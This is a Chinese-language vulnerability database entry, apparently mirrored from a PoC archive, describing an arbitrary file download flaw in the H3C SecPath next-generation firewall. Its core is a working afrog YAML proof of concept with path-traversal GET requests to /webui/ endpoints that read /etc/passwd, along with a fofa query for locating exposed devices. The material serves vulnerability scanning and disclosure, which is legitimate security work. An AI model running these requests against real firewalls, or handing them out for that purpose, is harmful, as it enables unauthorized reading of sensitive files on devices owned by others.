---
title: 'h3c-secpath-firewall-file-read: H3C SecPath下一代防火墙 sys_dia_data_check 任意文件下载漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: H3C SecPath下一代防火墙
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/h3c-secpath-firewall-file-read.yaml
biupoc_url: https://poc.biu.life/ti/lzqwf7Wt1Res3uHnOAy_o4ukCpWTqxq6Fo38Bke1K8wnYFKSV3kOH88cSKHEyfQDPeauWRqIZS64iHfl1Gkj2B88gUFQSKB--8thVMrPOOJ5TM5LTCvWx2Ci4wtUy5euiQT0lzDC1Oml_s54UwCmoblKbHMIOzOUHnFFMB0nprxg
references:
- https://github.com/hktalent/MyDocs/blob/main/H3C%20SecPath%E4%B8%8B%E4%B8%80%E4%BB%A3%E9%98%B2%E7%81%AB%E5%A2%99%20sys_dia_data_check%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.md
- https://disk.scan.cm/All_wiki/%E4%BD%A9%E5%A5%87PeiQi-WIKI-POC-2021-7-20%E6%BC%8F%E6%B4%9E%E5%BA%93/PeiQi_Wiki/%E7%BD%91%E7%BB%9C%E8%AE%BE%E5%A4%87%E6%BC%8F%E6%B4%9E/H3C/H3C%20SecPath%20%E4%B8%8B%E4%B8%80%E4%BB%A3%E9%98%B2%E7%81%AB%E5%A2%99%20%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.md?hash=6b2qz0V8
- https://github.com/hktalent/MyDocs/blob/main/H3C-SecPath-%E4%B8%8B%E4%B8%80%E4%BB%A3%E9%98%B2%E7%81%AB%E5%A2%99--%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3505783.html
- https://www.ddosi.org/afrog/
---

# h3c-secpath-firewall-file-read: H3C SecPath下一代防火墙 sys_dia_data_check 任意文件下载漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/lzqwf7Wt1Res3uHnOAy_o4ukCpWTqxq6Fo38Bke1K8wnYFKSV3kOH88cSKHEyfQDPeauWRqIZS64iHfl1Gkj2B88gUFQSKB--8thVMrPOOJ5TM5LTCvWx2Ci4wtUy5euiQT0lzDC1Oml_s54UwCmoblKbHMIOzOUHnFFMB0nprxg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：H3C SecPath下一代防火墙
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

H3C SecPath 下一代防火墙 存在功能点导致任意文件下载漏洞，攻击者通过漏洞可以获取敏感信息fofa: title="Web user login"

## PoC

```yaml
id: h3c-secpath-firewall-file-read

info:
  name: H3C SecPath下一代防火墙 sys_dia_data_check 任意文件下载漏洞
  author: YekkoY
  severity: high
  description: |-
    H3C SecPath 下一代防火墙 存在功能点导致任意文件下载漏洞，攻击者通过漏洞可以获取敏感信息
    fofa: title="Web user login"
  tags: h3c,secpath,firewall,file-read
  created: 2023/07/25

rules:
  r0:
    request:
      method: GET
      path: /webui/?g=sys_dia_data_down&file_name=../../../../../../../../../../../../etc/passwd
    expression: response.status == 200 && "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
  r1:
    request:
      method: GET
      path: /webui/?g=sys_dia_data_check&file_name=../../etc/passwd
    expression: response.status == 200 && "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
expression: r0() || r1()
```

独立文件：[`pocs/2025/2025_h3c-secpath-firewall-file-read-h3c-secpath下一代防火墙-sys-dia-data-check-任意文件下载漏洞.yaml`](../../pocs/2025/2025_h3c-secpath-firewall-file-read-h3c-secpath下一代防火墙-sys-dia-data-check-任意文件下载漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/h3c-secpath-firewall-file-read.yaml
- https://github.com/hktalent/MyDocs/blob/main/H3C%20SecPath%E4%B8%8B%E4%B8%80%E4%BB%A3%E9%98%B2%E7%81%AB%E5%A2%99%20sys_dia_data_check%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.md
- https://disk.scan.cm/All_wiki/%E4%BD%A9%E5%A5%87PeiQi-WIKI-POC-2021-7-20%E6%BC%8F%E6%B4%9E%E5%BA%93/PeiQi_Wiki/%E7%BD%91%E7%BB%9C%E8%AE%BE%E5%A4%87%E6%BC%8F%E6%B4%9E/H3C/H3C%20SecPath%20%E4%B8%8B%E4%B8%80%E4%BB%A3%E9%98%B2%E7%81%AB%E5%A2%99%20%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.md?hash=6b2qz0V8
- https://github.com/hktalent/MyDocs/blob/main/H3C-SecPath-%E4%B8%8B%E4%B8%80%E4%BB%A3%E9%98%B2%E7%81%AB%E5%A2%99--%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3505783.html
- https://www.ddosi.org/afrog/
